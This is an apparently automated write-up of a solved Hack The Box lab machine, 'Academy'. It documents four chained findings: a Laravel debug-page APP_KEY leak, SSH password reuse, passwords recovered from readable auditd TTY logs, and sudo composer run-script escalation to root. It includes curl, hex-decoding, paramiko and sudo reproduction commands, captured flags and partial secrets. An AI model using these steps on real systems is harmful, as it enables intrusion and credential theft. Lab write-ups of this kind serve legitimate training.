# Academy (HTB machine 297)

- **Difficulty** 47 (Easy), Linux
- **Started** 2026-11-27T14:03:14Z, IP `10.129.138.131`
- **ArTeX task** 139
- **User flag** `13c26c4ed327a92c973a644a0383b279` — accepted
- **Root flag** `3f92bb010ad21099a756f18da44842ee` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 91 blobs referencing `10.129.138.131`.
- ArTeX task `139`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Laravel debug mode on dev-staging-01.academy.htb leaks the full environment including APP_KEY, enabling CVE-2018-15133 X-XSRF-TOKEN deserialization RCE. (finding #279, `sensitive_data_exposure`)
  - **high** — The Laravel DB password in /var/www/html/academy/.env (<password omitted>) is reused as the SSH password for OS user cry0l1t3, giving an interactive shell. (finding #280, `credential_reuse`)
  - **medium** — auditd TTY keystroke logging in /var/log/audit/audit.log.3 (readable by the adm group, which cry0l1t3 is in) exposes mrb3n's plaintext password, enabling … (finding #281, `insecure_audit_logging`)
  - **critical** — mrb3n can run /usr/bin/composer as root via sudo; composer's run-script executes arbitrary shell commands, yielding a root shell and root.txt. (finding #282, `sudo_misconfiguration`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.138.131:80 (Apache/2.4.41, Ubuntu), HTTP vhost dev-staging-01.academy.htb. (finding #279)
- Application root disclosed by the stack trace: /var/www/html/htb-academy-dev-01. (finding #279)
- Parameters/data affected: framework environment (APP_ENV=local, APP_DEBUG on), APP_KEY, DB_HOST/DB_DATABASE/DB_USERNAME/DB_PASSWORD, REDIS_HOST/REDIS_PORT/REDIS_PASSWORD, mail settings. (finding #279)
- All routes of the vhost (the exception is raised during error logging, so any request triggers the dump). (finding #279)
- Asset: 10.129.138.131 (HackTheBox "Academy", Linux), service ssh/22 (OpenSSH, Ubuntu). (finding #280)
- OS principal: cry0l1t3 (uid 1002, groups cry0l1t3, adm). (finding #280)
- Secret source: /var/www/html/academy/.env — DB_CONNECTION=mysql, DB_USERNAME=dev, DB_PASSWORD=<redacted>, on the production Laravel copy served by academy.htb (distinct from the htb-academy-dev-01 copy whose debug dump showed the placeholder homestead:homestead / … (finding #280)
- Related interfaces used to reach the secret: <redacted> Laravel debug page (APP_KEY disclosure, finding 279) and the CVE-2018-15133 X-XSRF-TOKEN deserialization RCE documented there. (finding #280)
- Host/asset: 10.129.138.131 (HTB "Academy", Linux), SSH service on port 22. (finding #281)
- Filesystem: /var/log/audit/audit.log.3 (13 type=TTY records), directory /var/log/audit/ owned root:adm, mode drwxr-x---; files -r--r----- root adm. (finding #281)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #279 (high, `sensitive_data_exposure`) — Laravel debug mode on dev-staging-01.academy.htb leaks the full environment including APP_KEY, enabling CVE-2018-15133 X-XSRF-TOKEN deserialization RCE.**
- **Attack path:** The Laravel staging vhost dev-staging-01.academy.htb (application root /var/www/html/htb-academy-dev-01) serves an unauthenticated HTTP 500 Whoops/Ignition error page on every route, and because APP_DEBUG is enabled the page renders a full environment dump. A single plain GET returns the application APP_KEY (base64:<password omitted>/Xnz/90Ejq+DEEynggqubHWFj0=) together with DB_*, REDIS_* and mail configuration. The APP_KEY is Laravel's sole encryption/HMAC secret and is the key material required by CVE-2018-15133 (X-XSRF-TOKEN deserialization) and similar cookie/header deserialization RCEs.
- **Reproduction / commands:** (1) Make the two HTB hostnames resolve (no DNS in the environment): printf '10.129.138.131 academy.htb dev-staging-01.academy.htb\n' >> /etc/hosts (2) Request the staging vhost root with the matching Host header (TLS proxy bypass not needed; plain HTTP): curl -s --noproxy '*' -m 10 -H 'Host: dev-staging-01.academy.htb' -i http://10.129.138.131/ Observe HTTP/1.0 500 Internal Server Error and the Whoops error page … (3) Save and extract the environment values from the page: curl -s --noproxy '*' -H 'Host: dev-staging-01.academy.htb' http://10.129.138.131/ -o dev.html wc -c dev.html # 152779 python3 - <<'EOF' import re, html h = html.unescape(re.sub(r'<[^>]+>', ' ', open('dev.html' … (4) Resulting read: APP_KEY " base64:<password omitted>/Xnz/90Ejq+DEEynggqubHWFj0= ", plus the DB/Redis settings. Repeating with any other path (e.g. /composer.json) returns the same page. Note: the exact command used during the engagement was the first curl above (worker …

**Finding #280 (high, `credential_reuse`) — The Laravel DB password in /var/www/html/academy/.env (<password omitted>) is reused as the SSH password for OS user cry0l1t3, giving an interactive shell.**
- **Attack path:** The MySQL password stored in the Laravel application configuration file /var/www/html/academy/.env (DB_USERNAME=dev, DB_PASSWORD=<redacted>) is reused as the operating-system account password for local user cry0l1t3, so a secret readable from the web application layer converts directly into an interactive SSH shell on 10.129.138.131 and disclosure of user.txt.
- **Reproduction / commands:** (1) Add the vhosts to /etc/hosts (no DNS for HTB vhosts): 10.129.138.131 academy.htb dev-staging-01.academy.htb. (2) Confirm the SSH service: nmap -p22,80 -sV -T4 10.129.138.131 → 22/tcp open ssh OpenSSH, 80/tcp open http Apache httpd 2.4.41 (Ubuntu). (3) Obtain the application secret. Either read it directly as www-data after the Laravel APP_KEY / CVE-2018-15133 RCE on the dev vhost (finding 279), or confirm it on-host once a shell exists: cat /var/www/html/academy/.env → DB_USERNAME=dev / DB_PASSWORD=<redacted> (4) Reuse the DB password against the OS accounts (there is no ssh binary in the test container, so paramiko is used — see PoC): python3 poc_ssh_reuse.py → uid=1002(cry0l1t3) ... groups=...4(adm).

**Finding #281 (medium, `insecure_audit_logging`) — auditd TTY keystroke logging in /var/log/audit/audit.log.3 (readable by the adm group, which cry0l1t3 is in) exposes mrb3n's plaintext password, enabling horizontal privilege …**
- **Attack path:** The host records full TTY keystroke streams through auditd (type=TTY records), and the rotated file /var/log/audit/audit.log.3 is readable by the adm group (-r--r----- root adm). The low-privileged OS account cry0l1t3 (uid 1002) is a member of adm, so it can read those records and recover another user's plaintext password: <redacted> hex-encoded session contains su mrb3n immediately followed by the password, which authenticates over SSH as mrb3n.
- **Reproduction / commands:** (1) Authenticate to the host as the low-privileged account cry0l1t3 (password <password omitted> — obtained via the separate .env credential-reuse finding on this box) and confirm adm membership: ssh cry0l1t3@10.129.138.131 # password: <redacted> (2) Confirm the audit log set is group-readable and count TTY records per file: for f in /var/log/audit/audit.log*; do echo -n "$f "; grep -ac 'type=TTY' "$f"; done (3) Dump the TTY data= blobs from the rotated file and hex-decode them: grep -a 'type=TTY' /var/log/audit/audit.log.3 | grep -aoE 'data=[0-9A-Fa-f]+' # decode each value, e.g.: python3 -c "import binascii;print(binascii.unhexlify('6D7262336E5F41634064336D79210A'))" (4) Use the decoded password to log in as mrb3n (demonstrated here with paramiko because the container has no ssh binary): c = paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy()) c.connect('10.129.138.131', 22, username='mrb3n' …

**Finding #282 (critical, `sudo_misconfiguration`) — mrb3n can run /usr/bin/composer as root via sudo; composer's run-script executes arbitrary shell commands, yielding a root shell and root.txt.**
- **Attack path:** On the host academy (10.129.138.131), OS user mrb3n (uid 1001) is permitted by sudo to execute /usr/bin/composer as root. Because composer run-script executes the scripts entries of a project-local composer.json through a shell, pointing --working-dir at an attacker-writable directory and invoking run-script yields arbitrary command execution as uid 0. This was executed live: a single sudo invocation returned uid=0(root) and read /root/root.txt.
- **Reproduction / commands:** (1) Obtain a shell as mrb3n (SSH; password <password omitted>! in this environment). (2) Create an attacker-controlled composer project with a script entry: printf '%s' '{"scripts":{"x":"id; cat /root/root.txt; cp /root/root.txt /tmp/rootflag.txt; chmod 644 /tmp/rootflag.txt; ls -la /root"}}' > /tmp/comp/composer.json (3) Run composer as root through sudo, feeding the user's password on stdin (-S): echo '<redacted>' | sudo -S -u root /usr/bin/composer --working-dir=/tmp/comp run-script x 2>&1 (4) Read the output: the script runs as root, printing uid=0(root) gid=0(root) groups=0(root) and the contents of /root/root.txt; a copy is left at /tmp/rootflag.txt for retrieval (cat /tmp/rootflag.txt).

### Privilege escalation

- **Finding #279 (high) — Laravel debug mode on dev-staging-01.academy.htb leaks the full environment including APP_KEY, enabling CVE-2018-15133 X-XSRF-TOKEN deserialization …:** The Laravel staging vhost dev-staging-01.academy.htb (application root /var/www/html/htb-academy-dev-01) serves an unauthenticated HTTP 500 Whoops/Ignition error page on every route, and because APP_DEBUG is enabled the page renders a full environment dump. A single plain GET returns the application APP_KEY (base64:<password omitted>/Xnz/90Ejq+DEEynggqubHWFj0=) together with DB_*, REDIS_* and mail configuration. The APP_KEY is Laravel's sole encryption/HMAC secret and is the …
- **Finding #280 (high) — The Laravel DB password in /var/www/html/academy/.env (<password omitted>) is reused as the SSH password for OS user cry0l1t3, giving an interactive …:** The MySQL password stored in the Laravel application configuration file /var/www/html/academy/.env (DB_USERNAME=dev, DB_PASSWORD=<redacted>) is reused as the operating-system account password for local user cry0l1t3, so a secret readable from the web application layer converts directly into an interactive SSH shell on 10.129.138.131 and disclosure of user.txt.
- **Finding #281 (medium) — auditd TTY keystroke logging in /var/log/audit/audit.log.3 (readable by the adm group, which cry0l1t3 is in) exposes mrb3n's plaintext password …:** The host records full TTY keystroke streams through auditd (type=TTY records), and the rotated file /var/log/audit/audit.log.3 is readable by the adm group (-r--r----- root adm). The low-privileged OS account cry0l1t3 (uid 1002) is a member of adm, so it can read those records and recover another user's plaintext password: <redacted> hex-encoded session contains su mrb3n immediately followed by the password, which authenticates over SSH as mrb3n.
- **Finding #282 (critical) — mrb3n can run /usr/bin/composer as root via sudo; composer's run-script executes arbitrary shell commands, yielding a root shell and root.txt.:** On the host academy (10.129.138.131), OS user mrb3n (uid 1001) is permitted by sudo to execute /usr/bin/composer as root. Because composer run-script executes the scripts entries of a project-local composer.json through a shell, pointing --working-dir at an attacker-writable directory and invoking run-script yields arbitrary command execution as uid 0. This was executed live: a single sudo invocation returned uid=0(root) and read /root/root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 297).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=139` has status `done`, completed `2026-11-27T14:08:40.638975+00:00`.
- Findings recorded for this task: 4 (finding IDs #279, #280, #281, #282).
- Measured impact recorded in finding reports: #279: 1 of 1 unauthenticated requests to the vhost returned HTTP 500 (a 152,779-byte dev.html body) containing the environment dump; the APP_KEY value was recovered verbatim from that response (executed live). The dump was reproduced on multiple paths of the same vhost (/ … | #280: 1 of 1 targeted OS account accepted the .env DB password: <redacted> login as cry0l1t3 with <password omitted> succeeded on the first attempt, and the same value was then read verbatim from /var/www/html/academy/.env inside that session. 1 of 2 enumerated accounts showed reuse …

### Source references

- Queue entry: `notes/queue.json` (id 297, slug `academy-297`, state `solved`, retired `true`).
- Task record: `data/tasks/139/` (13 files; task name `HTB Academy (10.129.138.131)`).
- Local ARTEX task DB findings: #279, #280, #281, #282.
- Captured transcripts: `data/transcripts/conv-280.jsonl`, `data/transcripts/conv-281.jsonl`, `data/transcripts/conv-282.jsonl`, `data/transcripts/conv-283.jsonl`, `data/transcripts/exp139-planner.jsonl`, `data/transcripts/exp139-worker-i1787.jsonl`, `data/transcripts/exp139-worker-i1795.jsonl`, `data/transcripts/exp139-worker-i1797.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 91 blobs referencing `10.129.138.131`.
- Historical ARTEX run log: `.work/logs/box-297.log` (main checkout).
